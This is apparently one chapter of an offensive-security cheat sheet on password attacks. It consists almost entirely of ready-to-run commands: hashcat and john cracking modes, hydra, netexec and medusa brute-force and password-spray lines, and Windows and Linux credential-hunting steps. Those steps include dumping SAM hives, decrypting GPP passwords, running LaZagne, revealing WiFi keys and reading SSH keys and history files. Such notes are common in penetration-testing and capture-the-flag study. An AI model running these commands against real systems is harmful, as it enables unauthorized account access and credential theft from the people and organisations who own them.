# 12 — Password Attacks & Credential Harvesting

[← Back to index](README.md)

## 12.1 Offline Hash Cracking

```bash
# Identify hash type
hash-identifier 'HASH'
hashid 'HASH'
nth --text 'HASH'

# hashcat — mode reference
hashcat -m 0     hashes.txt rockyou.txt   # MD5
hashcat -m 100   hashes.txt rockyou.txt   # SHA1
hashcat -m 1000  hashes.txt rockyou.txt   # NTLM
hashcat -m 1800  hashes.txt rockyou.txt   # SHA-512crypt (Linux)
hashcat -m 3200  hashes.txt rockyou.txt   # bcrypt
hashcat -m 5600  hashes.txt rockyou.txt   # NTLMv2
hashcat -m 13100 hashes.txt rockyou.txt   # Kerberoast TGS
hashcat -m 18200 hashes.txt rockyou.txt   # AS-REP Roast

# With rules (more effective)
hashcat -m 1000 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# john
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
john hashes.txt --format=nt --wordlist=rockyou.txt
unshadow /etc/passwd /etc/shadow > combined.txt && john combined.txt

# gitea2hachcat 
python3 gitea2hashcat.py name.db
```

## 12.2 Online Brute Force

```bash
# Hydra
hydra -l admin -P rockyou.txt http-post-form '/login:username=^USER^&password=^PASS^:Invalid' TARGET
hydra -l admin -P rockyou.txt TARGET ssh -t 4
hydra -L users.txt -P rockyou.txt TARGET ftp
hydra -l admin -P rockyou.txt TARGET rdp

# netexec password spray
nxc smb TARGET -u users.txt -p passwords.txt --continue-on-success
nxc smb TARGET -u admin -H NTLM_HASH
nxc winrm TARGET -u user -p pass

# medusa
medusa -h TARGET -u admin -P rockyou.txt -M ssh
```

## 12.3 Credential Hunting — Windows

```bash
# Registry passwords
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'

# PowerShell history
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Credential Manager
cmdkey /list

# Unattend.xml (deployment credentials)
dir /s /b C:\unattend.xml C:\sysprep.xml C:\*unattend*.xml 2>nul

# GPP cpassword in SYSVOL
findstr /S /I cpassword \\DOMAIN\SYSVOL\*.xml
findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml
gpp-decrypt 'CPASSWORD_VALUE'

# SAM dump (requires SYSTEM)
reg save HKLM\SAM C:\Temp\SAM
reg save HKLM\SYSTEM C:\Temp\SYSTEM
reg save HKLM\SECURITY C:\Temp\SECURITY
# From Kali: 
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL

# Dictionary Files - Chrome 
gc 'C:\Users\<user>\AppData\Local\Google\Chrome\User Data\Default\Custom Dictionary.txt' | Select-String password

# Sticky Notes 
C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite
# Copy plum.sqlite*
strings plum.sqlite-***

# LaZagne tool 
.\lazagne.exe all 

# SessionGopher as Current Uer 
> Import-Module .\SessionGopher.ps1
> Invoke-SessionGopher -Target $NAME 

# Autologon with reg.exe 
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

# WiFi Passwords 
netsh wlan show profiles
netsh wlan show profile name="PROFILE_NAME" key=clear
```

## 12.4 Credential Hunting — Linux

```bash
# Config files with passwords
grep -r 'password\|passwd\|secret\|key' /var/www/ 2>/dev/null | grep -v '.js\|.css'
cat /var/www/html/config.php 2>/dev/null
cat /var/www/html/.env 2>/dev/null

# SSH keys
find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null
cat ~/.ssh/id_rsa

# History files
cat ~/.bash_history
cat ~/.mysql_history

# Backup files
find / -name '*.bak' -o -name '*.old' -o -name '*.backup' 2>/dev/null
```

## 12.5 PuTTY-User-Key-File 

```bash
puttygen root.ppk -O private-openssh -o id_rsa
puttygen root.ppk -O public-openssh -o rd_rsa.pub

ssh -i id_rsa username@domain.local
```

---

[← Prev: 11 — Windows Privilege Escalation](12-windows-privilege-escalation.md) | [Next: 13 — Active Directory Attacks →](14-active-directory-attacks.md)
